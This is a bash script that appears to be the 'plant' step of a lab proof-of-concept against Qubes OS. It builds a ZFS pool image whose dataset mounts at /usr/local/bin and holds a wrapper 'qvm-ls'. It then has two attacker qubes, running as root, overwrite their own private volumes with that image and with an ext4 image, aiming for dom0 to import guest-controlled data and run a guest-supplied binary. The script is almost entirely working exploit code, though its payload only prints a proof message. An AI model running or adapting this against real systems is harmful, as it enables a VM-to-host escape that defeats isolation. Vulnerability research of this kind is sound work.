#!/bin/bash
set -uo pipefail
echo "### 05-plant $(date -u +%FT%TZ) host=$(hostname) boot_id=$(cat /proc/sys/kernel/random/boot_id) kernel=$(uname -r) env=nested-lab-u49v-on-aws3 KSM=on-at-L0"
B=/root/exp-u49-ver/blobs; mkdir -p $B
echo "=== F02 payload: a small exported ZFS pool whose dataset asks to be mounted at /usr/local/bin ==="
if [ ! -f $B/guestpool.img ]; then
  truncate -s 128M $B/guestpool.img
  L=$(losetup -f --show $B/guestpool.img)
  mkdir -p /tmp/u49v-mk
  zpool create -f -o cachefile=none -R /tmp/u49v-mk u49vguest "$L"
  zfs create -o mountpoint=/usr/local/bin u49vguest/bin
  printf '#!/bin/sh\necho "U49V-PROOF: this qvm-ls was supplied by qube e2e-u49v-att2 through its private volume" >&2\nexec /usr/bin/qvm-ls "$@"\n' > /tmp/u49v-mk/usr/local/bin/qvm-ls
  chmod 755 /tmp/u49v-mk/usr/local/bin/qvm-ls
  zfs get -H -o name,property,value mountpoint,setuid,exec,devices,overlay,canmount u49vguest/bin
  zpool export u49vguest
  losetup -d "$L"
  rmdir /tmp/u49v-mk 2>/dev/null || true
fi
ls -la $B/guestpool.img; sha256sum $B/guestpool.img
echo "dom0 /usr/local/bin before: $(ls -A /usr/local/bin | wc -l) entries; findmnt: $(findmnt -n -o SOURCE /usr/local/bin || echo none)"
echo "=== att1 (F01 payload) writes an ext4 filesystem labelled U49V-QUBE-WRITTEN over its own private volume ==="
qvm-start --skip-if-running e2e-u49v-att1
qvm-run -p -u root e2e-u49v-att1 'set -e; truncate -s 32M /tmp/p.img; mkfs.ext4 -q -F -L U49V-QUBE-WRITTEN /tmp/p.img; dd if=/tmp/p.img of=/dev/xvdb bs=1M conv=fsync status=none; sync; blkid -p -o export /dev/xvdb | grep -E "^(TYPE|LABEL)="'
qvm-shutdown --wait --timeout 120 e2e-u49v-att1
echo "=== att2 (F02 payload) writes the pool image over its own private volume ==="
qvm-start --skip-if-running e2e-u49v-att2
qvm-run -p -u root e2e-u49v-att2 'cat > /tmp/guestpool.img' < $B/guestpool.img
qvm-run -p -u root e2e-u49v-att2 'set -e; sha256sum /tmp/guestpool.img; dd if=/tmp/guestpool.img of=/dev/xvdb bs=1M conv=fsync status=none; sync; echo written'
qvm-shutdown --wait --timeout 120 e2e-u49v-att2
qvm-ls --raw-data --fields NAME,STATE e2e-u49v-att1 e2e-u49v-att2
for q in e2e-u49v-att1 e2e-u49v-att2; do echo "$q private -> $(readlink -f /dev/zvol/zp/qubes/$q/private)"; done
echo "=== stock udev view of the two halted qube volumes (expect ignored) ==="
for q in e2e-u49v-att1 e2e-u49v-att2; do udevadm info --query=property --name=$(readlink -f /dev/zvol/zp/qubes/$q/private) | grep -E '^(QUBES_IS_PART_OF_QVM_POOL|DM_UDEV_DISABLE_DISK_RULES_FLAG|ID_FS_TYPE|ID_FS_LABEL)='; done
